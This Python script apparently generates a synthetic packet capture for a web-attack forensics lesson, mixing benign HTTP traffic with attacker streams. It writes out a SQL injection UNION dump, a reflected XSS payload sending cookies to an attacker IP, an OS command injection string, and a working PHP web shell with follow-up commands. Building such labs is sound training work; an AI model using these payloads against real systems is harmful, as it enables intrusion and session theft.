#!/usr/bin/env python3
"""Generate 100% synthetic RFC 1918 / RFC 5737 web application attack lab PCAP for Lesson 19."""
import os
from scapy.all import Ether, IP, TCP, Raw, wrpcap

OUT = os.path.join(os.path.dirname(os.path.abspath(__file__)), "lesson19_web_attacks.pcap")

SRV_IP = "192.168.90.20"
SRV_MAC = "02:ec:ac:90:00:20"
BENIGN_IP = "192.168.90.51"
BENIGN_MAC = "02:ec:ac:90:00:51"
ATK_IP = "198.51.100.77"
ATK_MAC = "02:ec:ac:aa:00:77"

pkts = []
t = 1797771600.000000  # 2026-12-20 synthetic lab epoch

def add_pkt(p, dt=0.015):
    global t
    t += dt
    p.time = t
    pkts.append(p)

def http_stream(cli_ip, cli_mac, sport, req_bytes, resp_bytes, base_seq_c, base_seq_s, gap=1.25):
    global t
    t += gap
    # 3-way handshake
    add_pkt(Ether(src=cli_mac, dst=SRV_MAC)/IP(src=cli_ip, dst=SRV_IP)/TCP(sport=sport, dport=80, flags="S", seq=base_seq_c), 0.005)
    add_pkt(Ether(src=SRV_MAC, dst=cli_mac)/IP(src=SRV_IP, dst=cli_ip)/TCP(sport=80, dport=sport, flags="SA", seq=base_seq_s, ack=base_seq_c+1), 0.012)
    add_pkt(Ether(src=cli_mac, dst=SRV_MAC)/IP(src=cli_ip, dst=SRV_IP)/TCP(sport=sport, dport=80, flags="A", seq=base_seq_c+1, ack=base_seq_s+1), 0.006)

    cseq = base_seq_c + 1
    sseq = base_seq_s + 1

    # Client sends HTTP request
    add_pkt(Ether(src=cli_mac, dst=SRV_MAC)/IP(src=cli_ip, dst=SRV_IP)/TCP(sport=sport, dport=80, flags="PA", seq=cseq, ack=sseq)/Raw(load=req_bytes), 0.018)
    cseq += len(req_bytes)

    # Server ACKs request
    add_pkt(Ether(src=SRV_MAC, dst=cli_mac)/IP(src=SRV_IP, dst=cli_ip)/TCP(sport=80, dport=sport, flags="A", seq=sseq, ack=cseq), 0.008)

    # Server sends HTTP response
    add_pkt(Ether(src=SRV_MAC, dst=cli_mac)/IP(src=SRV_IP, dst=cli_ip)/TCP(sport=80, dport=sport, flags="PA", seq=sseq, ack=cseq)/Raw(load=resp_bytes), 0.024)
    sseq += len(resp_bytes)

    # Client ACKs response
    add_pkt(Ether(src=cli_mac, dst=SRV_MAC)/IP(src=cli_ip, dst=SRV_IP)/TCP(sport=sport, dport=80, flags="A", seq=cseq, ack=sseq), 0.006)

    # Clean FIN teardown
    add_pkt(Ether(src=cli_mac, dst=SRV_MAC)/IP(src=cli_ip, dst=SRV_IP)/TCP(sport=sport, dport=80, flags="FA", seq=cseq, ack=sseq), 0.010)
    add_pkt(Ether(src=SRV_MAC, dst=cli_mac)/IP(src=SRV_IP, dst=cli_ip)/TCP(sport=80, dport=sport, flags="FA", seq=sseq, ack=cseq+1), 0.010)
    add_pkt(Ether(src=cli_mac, dst=SRV_MAC)/IP(src=cli_ip, dst=SRV_IP)/TCP(sport=sport, dport=80, flags="A", seq=cseq+1, ack=sseq+1), 0.005)

def build_req(method, path, ua, extra_headers=None, body=b""):
    lines = [
        f"{method} {path} HTTP/1.1",
        "Host: portal.ecacademy-lab.test",
        f"User-Agent: {ua}",
        "Accept: */*",
        "Connection: close",
    ]
    if extra_headers:
        lines.extend(extra_headers)
    if body:
        lines.append(f"Content-Length: {len(body)}")
    return ("\r\n".join(lines) + "\r\n\r\n").encode() + body

def build_resp(status, ctype, body_bytes):
    lines = [
        f"HTTP/1.1 {status}",
        "Server: Apache/2.4.62 (Debian)",
        f"Content-Type: {ctype}",
        f"Content-Length: {len(body_bytes)}",
        "Connection: close",
    ]
    return ("\r\n".join(lines) + "\r\n\r\n").encode() + body_bytes

UA_BENIGN = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/131.0.0.0"
UA_PYREQ  = "python-requests/2.32.3"
UA_FF_ATK = "Mozilla/5.0 (X11; Linux x86_64) Gecko/20100101 Firefox/132.0"
UA_CURL   = "curl/8.10.1"

# Stream 0: Benign baseline product lookup
s0_body = b"<html><body><h1>Enterprise Router X400</h1><p>SKU: RTR-014 | Price: $420.00 | In Stock</p></body></html>"
http_stream(
    BENIGN_IP, BENIGN_MAC, 52110,
    build_req("GET", "/products?id=14", UA_BENIGN),
    build_resp("200 OK", "text/html; charset=utf-8", s0_body),
    100000, 200000, gap=0.0
)

# Stream 1: Benign baseline search
s1_body = b"<html><body><h2>Search results for: routers</h2><ul><li>Enterprise Router X400</li><li>Branch Router R200</li></ul></body></html>"
http_stream(
    BENIGN_IP, BENIGN_MAC, 52112,
    build_req("GET", "/search?q=routers", UA_BENIGN),
    build_resp("200 OK", "text/html; charset=utf-8", s1_body),
    110000, 210000, gap=2.40
)

# Stream 2: Attack 1a - SQL Injection probe (single quote -> 500 syntax error)
s2_body = b"Database error: SQLSTATE[42000]: Syntax error near '''' at line 1\n"
http_stream(
    ATK_IP, ATK_MAC, 44801,
    build_req("GET", "/products?id=14%27", UA_PYREQ),
    build_resp("500 Internal Server Error", "text/plain; charset=utf-8", s2_body),
    300000, 400000, gap=4.15
)

# Stream 3: Attack 1b - SQL Injection UNION SELECT data dump (inflated Content-Length)
s3_body = (
    b"<html><body><h1>Enterprise Router X400</h1>"
    b"<p>SKU: RTR-014 | Price: $420.00 | In Stock</p>\n"
    b"<div class=\"row\">admin|superadmin|admin@ecacademy-lab.test</div>\n"
    b"<div class=\"row\">jsmith|analyst|jsmith@ecacademy-lab.test</div>\n"
    b"<div class=\"row\">svc_backup|service|backup@ecacademy-lab.test</div>\n"
    b"</body></html>"
)
http_stream(
    ATK_IP, ATK_MAC, 44802,
    build_req("GET", "/products?id=14%20UNION%20SELECT%20username,role,email%20FROM%20users--", UA_PYREQ),
    build_resp("200 OK", "text/html; charset=utf-8", s3_body),
    310000, 410000, gap=3.20
)

# Stream 4: Attack 2 - Reflected Cross-Site Scripting (XSS)
s4_uri = "/search?q=%3Cscript%3Edocument.location%3D%27http%3A%2F%2F198.51.100.77%2Fcollect%3Fc%3D%27%2Bdocument.cookie%3C%2Fscript%3E"
s4_body = (
    b"<html><body><h2>Search results for: "
    b"<script>document.location='http://198.51.100.77/collect?c='+document.cookie</script>"
    b"</h2><p>0 matching products found.</p></body></html>"
)
http_stream(
    ATK_IP, ATK_MAC, 44803,
    build_req("GET", s4_uri, UA_FF_ATK),
    build_resp("200 OK", "text/html; charset=utf-8", s4_body),
    320000, 420000, gap=4.80
)

# Stream 5: Attack 3 - OS Command Injection via POST /api/netdiag
s5_req_body = b"host=127.0.0.1%3Bid%3Buname%20-a"
s5_resp_body = (
    b"PING 127.0.0.1 (127.0.0.1) 56(84) bytes of data.\n"
    b"64 bytes from 127.0.0.1: icmp_seq=1 ttl=64 time=0.042 ms\n"
    b"uid=33(www-data) gid=33(www-data) groups=33(www-data)\n"
    b"Linux portal-web-01 6.12.0-lab x86_64 GNU/Linux\n"
)
http_stream(
    ATK_IP, ATK_MAC, 44804,
    build_req("POST", "/api/netdiag", UA_PYREQ,
              extra_headers=["Content-Type: application/x-www-form-urlencoded"],
              body=s5_req_body),
    build_resp("200 OK", "text/plain; charset=utf-8", s5_resp_body),
    330000, 430000, gap=5.10
)

# Stream 6: Attack 4a - Web Shell multipart upload
php_shell = b"<?php /* SYNTHETIC LAB SHELL */ if(isset($_GET['cmd'])){ echo shell_exec($_GET['cmd']); } ?>\n"
boundary = "----LabBoundary77"
s6_req_body = (
    f"--{boundary}\r\n"
    f'Content-Disposition: form-data; name="avatar"; filename="sys_health.php"\r\n'
    f"Content-Type: application/x-php\r\n\r\n"
).encode() + php_shell + f"\r\n--{boundary}--\r\n".encode()
s6_resp_body = f'{{"status":"uploaded","path":"/uploads/sys_health.php","size":{len(php_shell)}}}'.encode()
http_stream(
    ATK_IP, ATK_MAC, 44805,
    build_req("POST", "/uploads/avatar.php", UA_CURL,
              extra_headers=[f"Content-Type: multipart/form-data; boundary={boundary}"],
              body=s6_req_body),
    build_resp("201 Created", "application/json", s6_resp_body),
    340000, 440000, gap=4.50
)

# Stream 7: Attack 4b - Web Shell command 1 (whoami)
http_stream(
    ATK_IP, ATK_MAC, 44806,
    build_req("GET", "/uploads/sys_health.php?cmd=whoami", UA_CURL),
    build_resp("200 OK", "text/plain; charset=utf-8", b"www-data\n"),
    350000, 450000, gap=1.80
)

# Stream 8: Attack 4c - Web Shell command 2 (hostname)
http_stream(
    ATK_IP, ATK_MAC, 44807,
    build_req("GET", "/uploads/sys_health.php?cmd=hostname", UA_CURL),
    build_resp("200 OK", "text/plain; charset=utf-8", b"portal-web-01\n"),
    360000, 460000, gap=1.40
)

# Stream 9: Attack 4d - Web Shell command 3 (cat /etc/os-release)
s9_body = b'PRETTY_NAME="Debian GNU/Linux 13 (trixie)"\nNAME="Debian GNU/Linux"\nVERSION_ID="13"\n'
http_stream(
    ATK_IP, ATK_MAC, 44808,
    build_req("GET", "/uploads/sys_health.php?cmd=cat%20/etc/os-release", UA_CURL),
    build_resp("200 OK", "text/plain; charset=utf-8", s9_body),
    370000, 470000, gap=1.60
)

wrpcap(OUT, pkts)
print(f"Wrote {len(pkts)} packets to {OUT}")
